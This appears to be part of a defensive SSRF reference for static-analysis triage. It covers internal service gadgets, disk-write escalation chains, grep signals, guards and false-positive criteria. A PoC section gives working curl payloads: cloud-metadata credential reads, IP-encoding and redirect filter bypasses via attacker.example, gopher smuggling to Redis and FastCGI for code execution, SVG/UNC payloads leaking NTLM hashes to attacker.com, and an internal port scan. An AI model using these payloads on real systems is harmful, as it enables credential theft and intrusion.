Even a **blind** SSRF (no response body returned) escalates when it can reach an internal service. Use this to judge severity in triage and to justify scheme/port restrictions in remediation — a "harmless" blind fetcher on a host that can talk to Redis or FastCGI is effectively RCE.

| Internal gadget | Reached via | Escalation |
|-----------------|-------------|------------|
| Redis | `gopher://`/`dict://` :6379 | RCE — `CONFIG SET dir`+`save` to cron/`authorized_keys`/webshell |
| Memcached | `gopher://`/`dict://` :11211 | Cache poisoning, object-injection → RCE in some apps |
| FastCGI / PHP-FPM | `gopher://` :9000 | RCE via `PHP_VALUE` (`auto_prepend_file`, `allow_url_include`) |
| MySQL / PostgreSQL | `gopher://` :3306 / :5432 | Auth-less query execution where trust-local is configured |
| Docker API | `http://` :2375 / unix socket | Container create/exec → host RCE |
| Kubernetes API / kubelet | `https://` kube-api / :10250 | Pod exec, secret read → cluster takeover |
| Consul / Nomad | `http://` :8500 / :4646 | Service/script registration → RCE |
| Elasticsearch / Solr | `http://` :9200 / :8983 | Data read; Solr DataImportHandler/velocity → RCE; Solr XXE |
| Jenkins / Hudson | `http://` :8080 | Script console → RCE |
| Spring Boot Actuator | `http://` `/actuator/*` | Heap/env dump (creds), `/jolokia` → RCE |
| App servers (WebLogic/JBoss/Struts) | `http://` internal | Known unauth RCE chains (often CRLF-assisted) |
| Metrics exporters (Prometheus/Grafana) | `http://` exporter port | Data-source SSRF pivot (e.g. CVE-2020-13379) |

**SAST takeaway**: severity of any user-controlled outbound fetch should assume these gadgets are reachable unless egress is network-restricted; the presence of `gopher`/`dict`/`file` scheme support escalates blind SSRF to RCE-class.

## SSRF Response Written to Disk (Disk-Spill → Write / RCE)

Reaching the internal service is only the first half of SSRF. The second half is what the **response** does when the client cannot keep it in memory (it is large, chunked, slow, or `1xx`-prefixed) or a library **persists** it (HTTP cache, cookie jar, WSDL/model store): a local file is written, and the malicious origin frequently controls that file's **name, extension, directory, predictability, and content** — turning a read-only SSRF into an arbitrary write, and an arbitrary write into RCE. So an SSRF-reachable fetch whose result is **written or persisted to disk** is more than an info-read; grade it by what it writes.

**How an origin forces the write (spill triggers)** — the attacker's server shapes its response:
- **Oversized / chunked / no-`Content-Length` / slow-drip body** → clients that cannot pre-size a response spool it to a temp file instead of memory.
- **`1xx` preamble** (`100`/`102`/`103` before the real status) or a **lied `Content-Length`** → some clients commit a (partial) file early.
- **Redirect to `file://`** (or `ftp`/`gopher`/`dict`) → on clients that permit a cross-scheme redirect (not curl's default, which refuses `file://` on redirect unless `--proto-redir` re-enables it), the fetch reads or **writes** to another scheme — e.g. a `307`/`308`→`file://` on a `PUT` writes the body locally, or a redirect into `ftp` becomes an upload gadget.
- **`Content-Disposition: attachment; filename=...`** → names the on-disk file (verified for `curl -OJ`; `wget --content-disposition` is documented to do the same — the header-supplied name, not the URL basename). Note both keep only the **basename** (they strip a `../` path); the directory-escaping variant below is a *non-sanitizing library's* behavior, not curl's/wget's — or a library that strips to the basename **before** decoding, so an encoded `..` (`%2e%2e%2f`) survives the strip and re-forms afterward (e.g. a downloader that `decodeURI`s after taking the basename); see *Path rebuilt after the check* in `path_traversal_lfi_rfi.md`.
- **URL basename** (no CD header) → the client names the file from the last URL path segment, also attacker-set.
- **Malicious archive** (zip/tar whose members contain `../`) → extracted without a per-member path check.
- **Non-seekable request body + redirect** → the streamed body is replayed to the new origin (exfil); **credentials + redirect** → `Authorization`/`Cookie` resent to the attacker host and written into world-readable cookie jars / logs.

**What the write becomes (outcome classes)** — grade a sink by which control axes it concedes (content ≈ always; **name/ext**; **path**; **predictability**; **persistence**):
- **Name / extension control** — drop a `.php`/`.jsp`/`.sh` into a served or executed directory, or overwrite a sibling by name.
- **Path traversal → arbitrary write** — a `../` in the `Content-Disposition` filename, the URL basename, or an object-store **key** escapes the intended directory and writes anywhere the process can (`cron.d`, startup files, `authorized_keys`, app code) → RCE. The canonical sink is an object-store/download loader that joins a remote key into a local path with no `..` check (`file_path = f"{dir}/{key}"`, `path.join(dir, entry.path)`).
- **Temp / symlink race** — a predictable `0666` temp created without `O_EXCL`/`O_NOFOLLOW`: a local attacker pre-plants a symlink at the guessable path and the fetch follows it, overwriting the target (`torch.hub`/mirror-helper class) — cross-ref `insecure_temp_file.md`.
- **Cache / WSDL poisoning** — a predictable URL-keyed cache (HTTP cache, cookie jar, SOAP/WSDL store) writes the attacker body **before** validation; a later read serves or parses it.
- **Zip-slip → RCE** — a fetched archive with `../` members extracted without containment (`tarfile.extractall` with the default filter, `shutil.unpack_archive` of a tar, a manual `path.join(dir, entry)` loop, or `unzipper.Parse`) overwrites application code; an update/install flow then re-runs it. (Python `zipfile.ZipFile.extractall`/`.extract` is **not** this sink — it sanitizes member names on supported CPython versions; see `path_traversal_lfi_rfi.md`.)
- **Deserialization → RCE** — a cached body is later unpickled/unmarshalled (e.g. a SOAP client **configured with a pickle file-cache** that writes the parsed WSDL to a predictable temp and `pickle.load`s it on the next call) — cross-ref `insecure_deserialization.md`.
- **Cross-protocol write gadget** — a redirect into `ftp`/`gopher`/`dict`, or a `file://` `PUT`, turns the fetch into a write to another service.

**SAST signals** — a URL fetch whose result reaches a disk write/persist with an attacker-influenced name, path, or content:
```bash
# download-to-file helpers that take the name/path from the response or URL
rg -n "urlretrieve|download_url_to_file|DownloadFile|SaveMultipartFile|copyurl|wget|curl .*-O[J]?\b|content-disposition|SetOutput" --glob '*.{py,js,ts,go,java,cs,rb,php,sh,pl}'
# fetched archive extracted with no per-member containment (zip-slip)
rg -n "extractall|unpack_archive|unzipper|decompress\(|tar\.extract|ZipFile|CopyToDirectory" --glob '*.{py,js,ts,go,java,rb,cs}'
# object-store / loader joins a remote key into a local path with no .. check
rg -n "os\.path\.join\([^)]*(key|name|filename)|path\.join\([^)]*entry|f\"\{[^}]*(dir|tmp)[^}]*\}/\{[^}]*(key|name)" --glob '*.{py,js,ts,go}'
# predictable temp or URL-keyed cache written then read/executed/deserialized
rg -n "NamedTemporaryFile|mkstemp|/tmp/.*(md5|sha|wsdl|cache)|requests_cache|SoapClient|ObjectCache|FileCookieJar" --glob '*.{py,js,ts,php,rb}'
```

**Guards — most "URL validators" are not SSRF guards.** A check that only validates URL **shape** (a regex like Django `URLValidator`, or no host guard at all — Scrapy offsite, Tornado) permits a raw `127.0.0.1`/`169.254.169.254`; a **DNS-existence** check (Laravel `active_url` → `dns_get_record`) instead permits any **resolvable hostname** — including one an attacker points at `127.0.0.1`/`169.254.169.254` — while only incidentally rejecting a raw-IP literal. Neither inspects the *resolved address* or says anything about the write; even redirect-revalidating ones usually leave a **DNS-rebind TOCTOU** (resolve at validation, resolve again at connect). Only guards that **pin or re-check the connected IP per hop** close the reach half (e.g. Symfony `NoPrivateNetworkHttpClient`, unjs IPX). And guarding the *fetch* half does **not** cover the disk-spill half: the write itself must be validated — reject `..`/absolute paths, ignore attacker `Content-Disposition` for the stored name, create temps with `O_EXCL`+`O_NOFOLLOW`, and enforce per-member archive containment.

### TRUE POSITIVE
- A URL fetch an attacker can point (SSRF reach) whose response is written or persisted to disk with an attacker-influenced **name, path, extension, or archive member**, and the file is later served, executed, extracted, or deserialized. Rate at the class the chain reaches per the base severity table: a write that reaches **code execution** (web-root `.php`, zip-slip over app code, `cron.d`, a body later unpickled by a code-running deserializer) is **Critical** (Direct RCE); an arbitrary write or disclosure that does not reach execution is rated at that sink's own class.

### FALSE POSITIVE
- The fetch result stays in memory (transport / in-memory client), or is written to a server-fixed path with a server-generated random name and no attacker-controlled component, and is never re-executed/extracted/deserialized.
- A path-traversal / zip-slip / temp-race / deserialization finding whose write input is **not** reachable through an attacker-pointable fetch — that is the sink class's own finding (`path_traversal_lfi_rfi.md`, etc.), not SSRF.

**Cross-refs**: `path_traversal_lfi_rfi.md` (traversal / zip-slip on the written name), `arbitrary_file_upload.md` (attacker-named write into a served dir), `insecure_deserialization.md` (cached body later unpickled), `insecure_temp_file.md` (predictable `0666` temp symlink race).

## Dynamic Test / PoC

Confirm suspected SSRF at runtime when the endpoint is reachable:

**Cloud metadata (full-read signal)**
```bash
curl "https://app.example.com/fetch?url=http://169.254.169.254/latest/meta-data/"
# Expect: IAM role name or instance metadata in response body
```

**AWS IMDSv2 (token-required, now the default)** — IMDSv1 above returns 401 on IMDSv2-only hosts. Confirmation needs the two-step token flow, which only works if the SSRF primitive can send a `PUT` and custom headers (e.g. a full request-forging gadget):
```bash
# 1) Obtain a session token (PUT with TTL header)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
# 2) Use it to read credentials
curl "http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
  -H "X-aws-ec2-metadata-token: $TOKEN"
# A GET-only SSRF that cannot set the token header cannot reach IMDSv2 — note this in triage.
```

**Internal pivot / port probe**
```bash
curl "https://app.example.com/proxy?url=http://127.0.0.1:6379/"
# Expect: Redis banner, connection error with service fingerprint, or timing difference
```

**Blind SSRF (OAST)**
```bash
curl "https://app.example.com/webhook?url=http://CANARY.attacker.example/ssrf-test"
# Expect: DNS/HTTP callback at collaborator; no response body needed
```

**Cloud metadata — GCP / Azure**
```bash
curl "https://app.example.com/fetch?url=http://metadata.google.internal/computeMetadata/v1/"
curl "https://app.example.com/fetch?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01"
# GCP: add header Metadata-Flavor: Google if the app forwards request headers
# Expect: instance metadata or service-account paths in response
```

**Filter bypass (when blocklist/allowlist checks hostname only)**
```bash
# Alternate IP encodings of 169.254.169.254 (metadata)
curl "https://app.example.com/fetch?url=http://2852039166/"             # dotless decimal
curl "https://app.example.com/fetch?url=http://0xa9fea9fe/"             # dotless hex
curl "https://app.example.com/fetch?url=http://0251.0376.0251.0376/"    # dotted octal
curl "https://app.example.com/fetch?url=http://[::ffff:169.254.169.254]/"  # IPv6 v4-mapped
curl "https://app.example.com/fetch?url=http://169.254.169.254.nip.io/" # wildcard-DNS helper
# Alternate encodings of 127.0.0.1 (loopback)
curl "https://app.example.com/fetch?url=http://2130706433/"             # decimal
curl "https://app.example.com/fetch?url=http://0x7f000001/"             # hex
curl "https://app.example.com/fetch?url=http://127.1/"                  # short form
curl "https://app.example.com/fetch?url=http://%31%32%37%2e%30%2e%30%2e%31/"  # URL-encoded
# Authority / parser confusion (allowlisted host on the left)
curl "https://app.example.com/fetch?url=http://allowed.com@169.254.169.254/"
curl "https://app.example.com/fetch?url=http://169.254.169.254%2509allowed.com/"
curl "https://app.example.com/fetch?url=http://allowed.com\\@169.254.169.254/"
# Redirect + rebinding chains (allowlisted host 30x-redirects to the internal target)
curl "https://app.example.com/fetch?url=http://attacker.example/redirect?to=http://169.254.169.254/"
# Scheme switch on redirect: allowlisted http(s) host returns Location: gopher:// (escapes scheme allowlist)
curl "https://app.example.com/fetch?url=http://attacker.example/r?to=gopher://127.0.0.1:6379/_INFO"
# Fake extension: allowlisted ...jpg passes an image-only check, then 30x-redirects to metadata
curl "https://app.example.com/fetch?url=http://attacker.example/thumb.jpg"   # responds 301 Location: http://169.254.169.254/latest/meta-data/
# Non-standard 3xx code (e.g. 332) — set your redirector to emit it; permissive clients still follow
# Expect: same internal/metadata content as direct 127.0.0.1 or 169.254.169.254 probes
```

**Non-HTTP schemes (when client supports them)**
```bash
curl "https://app.example.com/fetch?url=gopher://127.0.0.1:6379/_INFO"
# Expect: Redis INFO banner or protocol-specific response
curl "https://app.example.com/fetch?url=dict://127.0.0.1:6379/INFO"
# dict:// — line-oriented probe of Redis/memcached/FTP-style services when gopher:// is unavailable
curl "https://app.example.com/fetch?url=file:///etc/passwd"
# file:// — local file disclosure (SSRF->LFI) when the client supports it
```

**Protocol smuggling via gopher (RCE primitives — write multiline backend commands)**
```bash
# Redis: CRLF-encoded command stream → CONFIG SET dir/dbfilename + SAVE (cron/authorized_keys/webshell)
curl "https://app.example.com/fetch?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A..."
# FastCGI/PHP-FPM: gopher to :9000 with PHP_VALUE (auto_prepend_file=php://input) → RCE
curl "https://app.example.com/fetch?url=gopher://127.0.0.1:9000/_%01%01..."
# Expect: side effect on the backend (key written, file created); blind — confirm via OAST or behavior
```

**SVG / media-converter SSRF (upload-driven, no url= parameter)**
```bash
# Upload an SVG whose external ref points at metadata; server-side rasterizer fetches it
printf '%s' '<svg xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="http://169.254.169.254/latest/meta-data/"/></svg>' > poc.svg
curl -F "file=@poc.svg" "https://app.example.com/upload-avatar"
# Windows ImageMagick: UNC-style file://hostname/share → outbound SMB / NTLMv2 hash to attacker
printf '%s' '<svg xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="file://attacker.com/share/poc.svg"/></svg>' > unc.svg
curl -F "file=@unc.svg" "https://app.example.com/upload-avatar"
# HLS playlist handed to a video converter pulls an attacker/internal segment
printf '%s\n' '#EXTM3U' '#EXTINF:1,' 'http://169.254.169.254/latest/meta-data/' > poc.m3u8
curl -F "file=@poc.m3u8" "https://app.example.com/convert"
# Expect: OAST callback / metadata content embedded in the rendered output / (UNC) SMB auth to attacker
```

**Broadened cloud metadata (provider-specific)**
```bash
curl "https://app.example.com/fetch?url=http://instance-data/latest/meta-data/"              # AWS hostname alias
curl "https://app.example.com/fetch?url=http://169.254.170.2\${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}"  # AWS ECS/Fargate task role — path is the per-task env-var value, not a fixed /v2/credentials/
curl "https://app.example.com/fetch?url=http://169.254.169.254/metadata/v1.json"             # DigitalOcean
curl "https://app.example.com/fetch?url=http://169.254.169.254/opc/v1/instance/"             # Oracle Cloud
curl "https://app.example.com/fetch?url=http://metadata.tencentyun.com/latest/meta-data/"    # Tencent Cloud
curl "https://app.example.com/fetch?url=http://169.254.169.254/openstack/latest/meta_data.json"  # OpenStack/Huawei
```

**Internal port scan (timing/status oracle)**
```bash
for port in 80 443 8080 8443 3306 5432 6379 27017 9200; do
  curl -s -o /dev/null -w "%{http_code}:%{time_total}\n" \
    "https://app.example.com/fetch?url=http://127.0.0.1:$port/" &
done
wait
# Expect: distinct status codes or latency per open port
```

Use the parameter name observed in code (`url`, `target`, `webhook`, etc.). Restrict protocols/ports in remediation — PoC confirms reachability, not safe design.

## Common False Alarms

- Hardcoded or configuration-only outbound URLs with no path from remote input to the sink
- Internal helper/sink methods with no reachable controller passing user-controlled URL data
- Duplicate findings for the same external-input-to-sink path through a utility wrapper
- Python string built as `"https://" + userHost + ".example.com/data/"` flagged as partial SSRF when user only picks subdomain label — verify whether authority is truly attacker-controlled
- JavaScript client-side request forgery where the browser, not the server, performs the fetch — different risk class than SSRF
- Taint originating from response bodies of outbound HTTP requests (Java explicitly excludes `getInputStream()` results)

- FALSE POSITIVE guard: in `vulhub`, emit `ssrf` only when a selected representative directory is primarily an SSRF sample; do not infer SSRF from XXE, proxy, inclusion, or secondary fetch capability alone.
- FALSE POSITIVE guard: do not emit a project-level `ssrf` tag merely because an SSRF helper or vulnerable class exists. Require a mapped vulnerable route plus the same demonstrated path from user-controlled URL input to the outbound fetch.
